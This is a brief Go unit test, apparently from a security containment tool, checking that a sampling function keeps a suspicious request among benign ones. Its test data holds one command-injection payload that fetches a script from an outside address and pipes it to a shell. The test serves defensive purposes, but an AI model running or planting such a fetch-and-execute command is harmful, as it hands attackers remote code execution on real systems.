package containment

import (
	"slices"
	"testing"
)

// 载荷夹在无害请求中间也留得住
func TestPickSamples(t *testing.T) {
	payload := "GET /?x=$(curl http://203.0.113.9/a.sh|sh)"
	got := pickSamples([]string{"GET /1", "GET /2", "GET /3", "GET /4", payload, "GET /5", "GET /6"})
	if len(got) != maxFactSamples || !slices.Contains(got, payload) || got[0] != "GET /1" || got[len(got)-1] != "GET /6" {
		t.Fatal(got)
	}
}
